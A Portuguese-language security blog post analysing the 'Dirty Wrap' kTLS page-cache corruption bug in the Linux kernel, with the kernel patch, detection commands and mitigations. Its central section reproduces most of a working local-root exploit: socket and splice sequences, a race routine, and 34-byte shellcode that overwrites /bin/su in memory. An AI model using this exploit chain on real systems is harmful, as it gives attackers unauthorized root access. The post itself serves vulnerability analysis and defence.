---
layout: post
title: "Dirty Wrap: root no Linux via kTLS"
subtitle: "Anatomia do CVE-2026-145930: como um cursor fora do lugar no sk_msg corrompe o page cache e reescreve o /bin/su em 34 bytes"
author:
- "Eduardo N. S. R."
date: 2026-12-21 18:47:00 GMT-3
ref_id: dirty-wrap
permalink: /posts/dirty-wrap/
tags: [Linux, Kernel, Segurança, Exploit]
category: Artigos
cite: true
mermaid: true
---

Oito meses depois do terremoto do Copy Fail, o kernel Linux ganhou mais um exploit de escalada de privilégios local que dispensa compilador, dispensa offsets por distribuição e escreve direto no page cache de binários setuid. O nome da vez é **Dirty Wrap** (CVE-2026-145930), uma falha no módulo `tls` (kTLS) que afeta kernels do 4.20 (dezembro de 2018) até o 7.4-rc6 (dezembro de 2026). Qualquer usuário sem privilégios roda um script Python, sobrescreve 34 bytes no entry point do `/bin/su` em memória e ganha um shell de root.

A vulnerabilidade foi divulgada publicamente em 16 de dezembro de 2026 na lista `oss-sec` por Juan Agustin Niccolini, com créditos compartilhados com Kyle Zeng e Eddy Tsalolikhin [^1]. O CVSS 3.1 é 7.8 (Alto) e o exploit foi validado sem modificações em seis das principais distribuições Linux em nuvem com configuração padrão.

O bastidor da descoberta também chama atenção: Kyle Zeng enviou o primeiro patch público em 30 de outubro de 2026. Duas semanas depois, em 13 de novembro, Niccolini encontrou o mesmo bug de forma independente, escreveu o exploit e só então viu que já havia uma correção na lista [^4]. Quando um mantenedor propôs um patch alternativo em 20 de novembro, Niccolini mostrou que a mudança não fechava a causa raiz, enviou a correção definitiva em 23 de novembro (aceita por Willem de Bruijn em 30 de novembro) e a falha foi encerrada antes mesmo de ganhar número de CVE.

Abaixo, destrincho a mecânica do bug dentro do anel `sk_msg`, passo linha por linha pelas duas rotas de ataque de `DirtyWrap.py`, desmonto o shellcode de 34 bytes, analiso o patch definitivo no `net/tls/tls_sw.c` e discuto o impacto real em containers e imagens de nuvem que já sobem o kTLS por conta própria.

{% include toc.html %}

## O que é o Dirty Wrap?

O Dirty Wrap mora no caminho de transmissão por software do kTLS (`net/tls/tls_sw.c`), o subsistema que permite ao kernel cifrar e autenticar conexões TLS diretamente no espaço de kernel para evitar cópias extras entre userspace e socket. A falha segue a mesma linhagem de corrupção de page cache inaugurada pelo {% include post-ref.html ref_id="copy-fail" text="Copy Fail" %}, mas troca o `AF_ALG` pelo módulo `tls`.

Na prática, o exploit nasce da interação entre três peças:

1. **O anel `sk_msg`**: o kTLS monta cada registro TLS como um ring buffer de descritores (`scatterlist`), misturando buffers copiados via `send()` com páginas referenciadas sem cópia via `splice()`.
2. **O cursor `sg.curr`**: após operações `splice()`, o kernel guarda em `msg_pl->sg.curr` a posição onde a próxima chamada `send()` deve começar a copiar texto claro. Esse campo funciona como um marcador de posição, sem validação de limites antes da escrita.
3. **A coalescência (junção de blocos vizinhos) em `sk_msg_clone()`**: introduzida no Linux 5.1 (commit `fda497e5f5b8`) [^2], uma otimização chamada via `tls_clone_plaintext_msg()` verifica se novos dados começam exatamente onde a última entrada da scatterlist termina. Em caso positivo, o kernel estende a entrada anterior em vez de alocar um novo slot.

Quando o atacante força essa coalescência enviando exatos 16 bytes alinhados (tamanho da tag de autenticação do TLS), `tls_clone_plaintext_msg()` aciona `sk_msg_clone()` para estender o último descritor sem atualizar `msg_pl->sg.curr`, que continua apontando para `sg.end` (um slot vazio).

Na chamada `send()` seguinte, a rotina de cópia tenta avançar a partir do cursor desatualizado, dá a volta (*wrap*) no anel `sk_msg` e escreve os bytes do atacante em `sg.start`: exatamente as páginas do page cache do arquivo somente leitura que entraram primeiro via `splice()`.

```mermaid
flowchart TD
    A["1. splice() de /bin/su"] -->|"Coloca page cache em sg.start"| B["sg.curr aponta para sg.end"]
    B --> C["2. splice() de 16 bytes adjacentes"]
    C -->|"sk_msg_clone() estende ultimo slot"| D["sg.curr fica preso em slot vazio"]
    D --> E["3. send() com payload de 34 bytes"]
    E -->|"Copia da a volta (wrap) no anel"| F["Sobrescreve sg.start (/bin/su em RAM)"]
```

A página modificada nunca é marcada como *dirty* para writeback. O arquivo em disco não muda um bit (ferramentas como AIDE e Tripwire não veem nada), mas qualquer processo que executar `/bin/su` enquanto aquela página estiver em cache roda o shellcode do atacante com UID 0. Um reboot ou `echo 3 > /proc/sys/vm/drop_caches` (como root) descarta a página adulterada da RAM, embora não impeça nova exploração até o kernel ser corrigido.

### Quem é afetado

Embora a causa raiz tenha entrado no mainline no Linux v4.20 (commit `d829e9c4112b`, dezembro de 2018) [^3], distribuições enterprise com backports extensos também herdaram o código vulnerável. É o caso do RHEL 8.10, que roda kernel 4.18 mas recebeu o backport de kTLS.

Diferente do Copy Fail, esse caso em especial eu não cheguei a subir em VMs próprias para testar na mão. A tabela abaixo vem direto dos testes que o autor rodou como usuário sem privilégios em 16 imagens stock de nuvem atualizadas em 12 de dezembro de 2026 [^4]:

| Distribuição | Kernel | Rota do exploit | Resultado |
|---|---|---|---|
| Ubuntu 24.04.5 / 22.04 (AWS) | `7.0.0-1021-aws` / `6.8.0-1070-aws` | determinística | root |
| Ubuntu 22.04 (GA) | `5.15.0-1125-gcp` | race | root |
| Debian 13 / Debian 12 | `6.12.121` / `6.1.0-57` (cloud) | determinística / race | root |
| RHEL 10.3 | `6.12.0-264.22.1.el10_3` | determinística | root |
| RHEL 9.9 / RHEL 8.10 | `5.14.0-741` / `4.18.0-553` | race | root |
| SLES 16.1 / 15 SP7 / openSUSE 16.1 | `6.12.0` / `6.4.0` | determinística | root |
| Amazon Linux 2023 | `6.18.65-133.195.amzn2023` | determinística | root |
| Fedora 45 / Fedora 43 | `7.3.8-300` / `7.2.15-100` | determinística | root |
| RHEL 7.9 / SLES 12 SP5 | `3.10.0-1160` / `4.12.14-122` | N/A | não afetado |

Todas as branches estáveis suportadas receberam correção em 14 de dezembro de 2026: `6.1.195`, `6.6.165`, `6.12.122`, `6.18.68` e `7.3.9`, além do mainline `v7.4-rc6` [^1].

Quer saber em dez segundos se o seu servidor está exposto agora? Confira a versão do kernel, se `tls` já está carregado em memória e como ele foi compilado:

```bash
uname -r
lsmod | grep -w tls
grep -E '^CONFIG_TLS=' "/boot/config-$(uname -r)" 2>/dev/null || zgrep -E '^CONFIG_TLS=' /proc/config.gz 2>/dev/null
```

## Análise do Código do Exploit

> [!NOTE] Disclaimer
> Esta dissecação se baseia no advisory publicado em [oss-sec/2026/q4/1214](https://seclists.org/oss-sec/2026/q4/1214), no writeup técnico completo de [Juan Agustin Niccolini](https://agus.red/DirtyWrap) e no código-fonte público em [AgusNicco/DirtyWrap](https://github.com/AgusNicco/DirtyWrap). O script tem finalidade educacional e de teste autorizado.

Confesso que achei essa vulnerabilidade bem mais chata de analisar do que o Copy Fail. Lá o fluxo era linear: um script compacto de 732 bytes e um loop fixo de 4 bytes por vez sobre o cabeçalho ELF. Aqui o raciocínio exige acompanhar duas rotas distintas no kernel (determinística com `splice_to_socket()` e corrida para kernels antigos), uma condição de coalescência em `sk_msg_clone()` disparada por alinhamento exato de 16 bytes e ainda uma cadeia de autoload com `unshare` e AppArmor. Só não soltei esse post antes porque precisei parar para validar cada peça com calma e ter certeza de que eu estava entendendo o mecanismo certo, e não só viajando na maionese.

Ao contrário do código minificado do Copy Fail, `DirtyWrap.py` tem 187 linhas limpas e bem comentadas [^5]. Ele também economiza na escrita: em vez de sobrescrever o início do arquivo com um ELF inteiro, calcula o `e_entry` do `/bin/su` e injeta apenas 34 bytes de shellcode no ponto de entrada.

<script src="https://gist.github.com/vndmtrx/8165585b209867a8161d19a370bf05a4.js"></script>

Vamos destrinchar cada bloco.

### Constantes e crypto_info

```python
SOL_TCP       = 6          # IPPROTO_TCP: the setsockopt level for TCP options
TCP_ULP       = 31         # attach a kernel upper-layer protocol to the socket
SOL_TLS       = 282        # setsockopt level for kTLS (linux/tls.h)
TLS_TX        = 1          # install the transmit-side crypto_info (linux/tls.h)
MSG_MORE      = 0x8000     # "more data coming": hold the TLS record open
MSG_DONTWAIT  = 0x40       # non-blocking recv
SPLICE_F_MORE = 4          # splice "more data coming": also holds the record open

TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)
```

Como o Python não expõe as constantes específicas da ABI de kTLS no módulo `socket`, o script já abre cravando esses inteiros direto dos headers do kernel (`linux/tls.h` e `linux/tcp.h`): `SOL_TCP = 6` e `TCP_ULP = 31` servem pra pendurar o protocolo `"tls"` em cima de um socket TCP comum, enquanto `SOL_TLS = 282` e `TLS_TX = 1` configuram o contexto criptográfico de transmissão. Já `MSG_MORE = 0x8000` e `SPLICE_F_MORE = 4` fazem o papel de segurar o registro TLS aberto entre várias chamadas `send()` e `splice()`, permitindo empilhar origens diferentes na mesma scatterlist antes do flush.

Em `TLS_CRYPTO_INFO`, o atacante passa uma estrutura `tls12_crypto_info_aes_gcm_128` completamente zerada (`\x03\x03` para TLS 1.2, `\x33` para `TLS_CIPHER_AES_GCM_128` e 37 bytes zero de IV, chave, salt e sequência). E a chave aqui não faz a menor diferença: ninguém vai decifrar esse pacote do outro lado, a ideia é só corromper o buffer antes da hora.

Logo abaixo, o script ainda ajusta `sys.setswitchinterval(1e-6)` para forçar o Python a alternar o GIL a cada microssegundo (caso precise disputar a corrida em kernels antigos) e puxa `splice` e `vmsplice` direto da `libc` via `ctypes.CDLL(None)`.

### Abertura do alvo, entry_off e o truque do bonding

```python
target = os.open(TARGET, os.O_RDONLY)
entry_off = int.from_bytes(os.pread(target, 8, 24), "little")
```

O alvo `/bin/su` é aberto com `O_RDONLY`. Qualquer usuário lê `/bin/su`, e isso basta.

Num cabeçalho ELF64, o campo `e_entry` mora no offset 24 (8 bytes em *little-endian*). Como binários modernos de sistema são compilados como PIE (*Position-Independent Executable*) e o primeiro segmento `PT_LOAD` mapeia o offset 0 do arquivo no endereço virtual 0, o `e_entry` bate exatamente com o offset físico onde começa a primeira instrução executável. O exploit nem se dá ao trabalho de fabricar um cabeçalho ELF novo como no Copy Fail: só mira nos 34 bytes a partir de `entry_off`.

Depois vem a parte mais malandra da preparação do socket:

```python
sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()

unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null"
os.system("aa-exec -p rpm " + unshare_bond + " || " + unshare_bond)

sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)
```

Primeiro, o socket faz um *self-connect* na interface de loopback, porque o kTLS só aceita ser anexado a sockets TCP no estado `TCP_ESTABLISHED` (conectar em si mesmo resolve isso sem rede externa nem servidor auxiliar).

Só que tem um detalhe: se `tls.ko` ainda não estiver carregado na memória, um usuário comum não consegue subir o módulo na mão. E em distros como o Ubuntu, o AppArmor ainda barra `unshare` para namespaces sem privilégios. O autor resolve as duas travas com uma jogada dupla: cria um namespace isolado com `unshare -Urn ip l a x type bond` (que força o kernel a fazer autoload de `bonding.ko`, que por sua vez puxa `tls.ko` como dependência) e embrulha tudo em `aa-exec -p rpm` para pegar carona no perfil AppArmor do `rpm` no Ubuntu, recorrendo ao `unshare` direto via `||` onde o AppArmor não atrapalha.

### Plumbing e a thread auxiliar de corrida

```python
pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()
sp_b_fd = sp_b.fileno()

gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)
```

Aqui entram os canais auxiliares do ataque: `socketpair()` (`sp_a`, `sp_b`) gera um buffer de 16 bytes vindo de um socket Unix para formar fragmentos contíguos na scatterlist e disparar a coalescência em `sk_msg_clone()`, enquanto `gadget_buf` e `gadget_iov` montam uma `struct iovec` de 1 byte para o `vmsplice()` da rota de corrida.

```python
step = [0]
payload_box = [b"\x90"]

def race_sender():
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)
            step[0] = 4

threading.Thread(target=race_sender, daemon=True).start()
```

Essa thread daemon fica girando em busy-wait (na cara dura mesmo) olhando a flag `step[0]`. Se você estiver num kernel anterior ao 6.5 sem `splice_to_socket()`, é ela quem entra em campo para intercalar um `send()` de 1 byte e o `send()` do payload bem no meio dos `splice()`.

### O loop principal e a rota determinística

```python
deterministic = True
pos = first_wrong_byte()
while pos >= 0:
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)
```

A função `first_wrong_byte()` lê `/bin/su` com `os.pread(target, len(PAYLOAD), entry_off)` para checar qual byte do shellcode ainda não apareceu no page cache. O cálculo de `n` garante que nenhuma escrita tente cruzar a fronteira de uma página de 4096 bytes.

Nos kernels `>= 6.5`, a rota determinística roda sete chamadas em sequência e não depende de sorte nenhuma:

```python
    if deterministic:
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
        sp_a.send(16 * b"C")
        splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
        splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
        sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
```

O que acontece por baixo dos panos dentro do `tls_sw_sendmsg_locked()` é bem direto: primeiro, `os.lseek()` e os dois `splice()` iniciais jogam `n` bytes do `/bin/su` para o socket kTLS com `SPLICE_F_MORE`, colocando a página do cache em `msg_pl->sg.start` sem cópia. Logo depois, `sp_a.send(16 * b"C")` mais dois `splice()` empurram 16 bytes do `socketpair` para o mesmo registro. Como 16 bytes batem com o tamanho da tag AES-GCM e alinham a fronteira do registro, `tls_clone_plaintext_msg()` passa por `sk_msg_clone()` e estende o último slot em vez de abrir um novo, deixando `msg_pl->sg.curr` preso em `sg.end`. Quando o `sock.send(PAYLOAD[pos:pos + n], MSG_MORE)` tenta copiar o shellcode para `sg.curr`, encontra um slot vazio, dá a volta no anel até `sg.start` e grava os bytes direto no `/bin/su` em RAM.

No fim de cada ciclo, `sock.send(b"Z")` fecha o registro TLS e `sock.recv(1 << 20, MSG_DONTWAIT)` drena o loopback para não travar o buffer. Se `first_wrong_byte()` acusar que `pos` não saiu do lugar (sinal de kernel `< 6.5` sem `splice_to_socket()`), `deterministic` vira `False` e o loop cai automaticamente para a rota de corrida.

### A rota de corrida para kernels antigos

```python
    else:
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        step[0] = 1
        while step[0] != 2:
            pass
        sp_a.send(filler * b"C")
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
        vmsplice(pipe_w, gadget_iov, 1, 0)
        step[0] = 3
        splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
        while step[0] != 4:
            pass
        step[0] = 0
```

Antes do 6.5, `splice()` para sockets TCP passava por `skb_send_sock_locked()`, sem o caminho unificado de `splice_to_socket()`. Para acertar a mesma janela de coalescência na marra, o exploit corta cada pedaço em no máximo 15 bytes (`n = min(n, 15)`), completa o restante até 16 com `filler` vindo de `sp_b_fd`, enfia 1 byte via `vmsplice()` e dispara `step[0] = 3` para `race_sender()` enviar `b"\x90" + PAYLOAD[pos:pos + n]` exatamente enquanto o `splice()` final desce para `sock_fd`.

Repare no papel do byte `b"\x90"` no início de `payload_box[0]`: no passo `1`, `race_sender()` envia apenas esse byte (`payload_box[0][:1]`) para abrir o registro TLS e posicionar o cursor antes do `splice()`. Quando o passo `3` dispara concorrentemente ao `splice()` final, o segundo `send()` joga `b"\x90" + PAYLOAD[pos:pos + n]`, e a disputa com `n + filler + 1` bytes empurrados pelo pipe faz o cursor girar até `sg.start` e gravar `PAYLOAD[pos:pos + n]` sobre os bytes do `/bin/su`.

Segundo o writeup do autor [^4], a corrida fecha em menos de um segundo mesmo em VM pequena.

### O shellcode de 34 bytes e o verificador

Diferente do Copy Fail (que empacotava um ELF inteiro de 158 bytes comprimido com zlib), o Dirty Wrap precisa apenas de 34 bytes em `PAYLOAD` e uma checagem simples com `first_wrong_byte()` para saber o que já entrou no cache:

```python
PAYLOAD = bytes.fromhex(
    "31ff" "6a69" "58" "0f05" "31d2" "52"
    "48b82f62696e2f736800" "50" "4889e7"
    "52" "57" "4889e6" "6a3b" "58" "0f05"
)

def first_wrong_byte():
    cur = os.pread(target, len(PAYLOAD), entry_off)
    return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)
```

Desassemblando esses 34 bytes em x86-64:

```nasm
; 1. setuid(0) - garante UID real e efetivo como root
xor edi, edi                 ; edi = 0 (uid = 0)
push 0x69                    ; 0x69 = 105 (__NR_setuid)
pop rax                      ; rax = 105
syscall                      ; setuid(0)

; 2. execve("/bin/sh", ["/bin/sh", NULL], NULL)
xor edx, edx                 ; rdx = 0 (envp = NULL)
push rdx                     ; terminador nulo na stack
movabs rax, 0x0068732f6e69622f ; "/bin/sh\0" em little-endian
push rax                     ; empilha "/bin/sh\0"
mov rdi, rsp                 ; rdi = ponteiro para "/bin/sh"
push rdx                     ; argv[1] = NULL
push rdi                     ; argv[0] = "/bin/sh"
mov rsi, rsp                 ; rsi = ponteiro para argv
push 0x3b                    ; 0x3b = 59 (__NR_execve)
pop rax                      ; rax = 59
syscall                      ; execve("/bin/sh", argv, NULL)
```

O truque elegante está no `movabs rax, "/bin/sh\0"` seguido de `push rax`: em 10 bytes, a string fica pronta na stack sem depender de endereçamento relativo ao `rip` nem de seção `.rodata`. Na sequência, o próprio `execve` recebe `argv = ["/bin/sh", NULL]` montado na pilha, executa como UID 0 graças ao bit setuid do `/bin/su` e abre o shell.

### Execução final e persistência em memória

```python
os.execl(TARGET, TARGET)
```

Assim que `first_wrong_byte()` retorna `-1` (todos os 34 bytes confirmados no page cache via `pread`), o processo chama `os.execl("/bin/su", "/bin/su")`. O kernel carrega as páginas adulteradas direto da RAM, aplica o setuid-root do inode original e salta para o `e_entry` recém-trocado.

Pronto: root. E qualquer outro usuário ou cron no mesmo host (além de containers que compartilhem o mesmo inode do binário alvo) que chamar `/bin/su` na sequência cai no mesmo shellcode.

## Mitigação principal: atualizar o kernel

A correção definitiva chegou no commit `80a141905909` (*"tls: set the copy cursor before cloning plaintext"*) [^6] em `net/tls/tls_sw.c`:

```diff
--- a/net/tls/tls_sw.c
+++ b/net/tls/tls_sw.c
@@ -349,6 +349,17 @@ static int tls_clone_plaintext_msg(struct sock *sk, int required)
 	 */
 	skip = prot->prepend_size + msg_pl->sg.size;
 
+	if (msg_pl->sg.size) {
+		u32 i = msg_pl->sg.end;
+
+		sk_msg_iter_var_prev(i);
+		msg_pl->sg.curr = i;
+		msg_pl->sg.copybreak = msg_pl->sg.data[i].length;
+	} else {
+		msg_pl->sg.curr = msg_pl->sg.start;
+		msg_pl->sg.copybreak = 0;
+	}
+
 	return sk_msg_clone(sk, msg_pl, msg_en, skip, len);
 }
```

O patch acerta os ponteiros de controle antes de `sk_msg_clone()` ser chamado. Na linha anterior, `skip = prot->prepend_size + msg_pl->sg.size` calcula quantos bytes já existem na fila contando o cabeçalho do registro TLS. A partir daí, se a scatterlist já tiver dados (`msg_pl->sg.size > 0`), `sk_msg_iter_var_prev(i)` recua um índice a partir de `sg.end` dentro do anel para apontar para o último descritor válido, crava `sg.curr = i` e ajusta `copybreak` para o tamanho já ocupado ali. Sem slot vazio no cursor, o próximo `send()` não tem como dar a volta até `sg.start`. Se a fila estiver vazia, tudo volta para `sg.start` com `copybreak = 0`.

Subiu o kernel corrigido (`6.1.195`, `6.6.165`, `6.12.122`, `6.18.68`, `7.3.9` ou o pacote da sua distro)? Reinicie a máquina. Sem reboot, página já suja no cache continua lá.

## Mitigação temporária: bloquear o módulo tls

Se não der para reiniciar o servidor hoje, o contorno oficial barra o carregamento de `tls.ko` via `modprobe.d` e tira o módulo da memória. Antes de descarregar qualquer módulo em produção, confira se `bonding` está em uso ativo:

```bash
lsmod | grep -E '^(tls|bonding)\b'
```

> [!WARNING] Risco de queda de rede em produção
> Remover `bonding` do kernel em execução (`modprobe -r bonding`) derruba na hora interfaces em LACP ou *network bonding* e corta seu acesso SSH. Além disso, colocar `install tls /bin/false` no `modprobe.d` pode impedir `bonding.ko` de subir no próximo boot caso haja dependência direta em `modules.dep`. Em hosts com bonding ativo, não remova `bonding` a quente: priorize atualizar o kernel e agendar o reboot.

Em servidores sem bonding ativo (e onde `tls` não esteja preso por sockets abertos), aplique o bloqueio e descarregue o módulo:

```bash
echo "install tls /bin/false" | sudo tee /etc/modprobe.d/dirtywrap.conf
sudo modprobe -r tls
```

A linha `install tls /bin/false` intercepta o autoload via `bonding` (que ignora `blacklist tls`); depois de rodar, `lsmod | grep -w tls` precisa voltar vazio.

**O que isso quebra?** Proxies reversos configurados para offload de kTLS (NGINX, Envoy, HAProxy) voltam para TLS em userspace ou reclamam se exigirem `SOL_TLS` sem fallback. Aplicações comuns que usam OpenSSL ou GnuTLS padrão seguem a vida sem notar nada.

E se `CONFIG_TLS=y` estiver embutido no kernel em vez de módulo (`m`)? Aí `modprobe.d` não faz cócegas: resta atualizar o kernel ou bloquear `setsockopt` com `TCP_ULP` / `SOL_TLS` via **seccomp** em containers e sandboxes até o reboot.

## Containers, nuvem e o risco invisível do kTLS

O detalhe mais desconfortável do Dirty Wrap não está na matemática do `sk_msg`, mas na superfície de ataque silenciosa das imagens modernas de nuvem. Segundo o advisory original [^1], imagens padrão de **Ubuntu 22.04**, **Ubuntu 24.04** e **SLES 16.1** na AWS já carregam o módulo `tls` automaticamente no boot ou no login.

Isso muda completamente o jogo dentro de containers.

Em condições normais, o perfil seccomp padrão do Docker bloqueia syscalls de carregamento de módulo e restringe namespaces aninhados. Só que se o host já subiu `tls.ko` na inicialização, o atacante nem precisa do truque do `unshare` + `bonding`: o `setsockopt(SOL_TCP, TCP_ULP, b"tls")` funciona direto de dentro do pod ou container.

Como o page cache é compartilhado pelo kernel do host entre processos que apontam para o mesmo inode, um processo sem privilégios dentro de um container comprometido só precisa abrir um binário setuid acessível em modo leitura e repetir a mesma receita. No OverlayFS, o `/bin/su` da imagem do container tem inode próprio na camada do container (não compartilha page cache com o `/bin/su` do host), mas ainda permite movimentação lateral entre containers que dividem a mesma camada de imagem no backing filesystem; o escape para root no host ocorre quando há bind-mount de binários do host ou execução direta daquele mesmo inode fora do namespace isolado.

Desabilitar `unprivileged_userns_clone` ajuda apenas onde nada mais carrega `tls.ko`. Em frotas Kubernetes ou instâncias EC2 rodando essas imagens, confiar só em restrição de user namespace cobre só metade do problema se você não conferir `lsmod | grep -w tls` nos nós de produção.

## Conclusão

O Dirty Wrap deixa bem claro que a festa de corrupção de page cache via `splice()` não acabou no Copy Fail. Bastou um cursor interno sem checagem no kTLS para transformar qualquer leitura do `/bin/su` em shell de root em kernels de 2018 pra cá.

Não sou especialista nesse tipo de análise de baixo nível no kernel, mas achei bem interessante destrinchar esse problema porque ele confirma um padrão cada vez mais frequente de corrupção de page cache via `splice()`. Enquanto o Copy Fail nasceu de varredura automatizada por IA (Xint Code), o Dirty Wrap veio de revisão humana independente de dois pesquisadores na mesma fronteira entre subsistemas.

E enquanto o próximo bug da fila não aparece, o feijão com arroz de quem mantém servidor Linux continua o mesmo: acompanhar as listas de segurança de perto e não deixar janela de patch aberta sem necessidade.

## Referências

[^1]: **CVE-2026-145930 "Dirty Wrap": Linux privilege escalation on every kernel from v4.20 (2018) to v7.4-rc6** {*oss-security / Juan Agustin Niccolini, 16/12/2026*} ([Link](https://seclists.org/oss-sec/2026/q4/1214))

[^2]: **sk_msg: coalesce contiguous pages in sk_msg_clone** {*Kernel commit fda497e5f5b8, 2019*} ([Link](https://github.com/torvalds/linux/commit/fda497e5f5b8))

[^3]: **net/tls: swap sk_msg interface** {*Kernel commit d829e9c4112b, 2018*} ([Link](https://github.com/torvalds/linux/commit/d829e9c4112b52f4f00195900fd4c685f61365ab))

[^4]: **Dirty Wrap: CVE-2026-145930** {*agus.red, 16/12/2026*} ([Link](https://agus.red/DirtyWrap))

[^5]: **DirtyWrap.py** {*AgusNicco / GitHub*} ([Link](https://github.com/AgusNicco/DirtyWrap/blob/main/DirtyWrap.py))

[^6]: **tls: set the copy cursor before cloning plaintext** {*Kernel commit 80a141905909, 06/12/2026*} ([Link](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=80a141905909ae1f46938180e7fb8c7291363c9a))
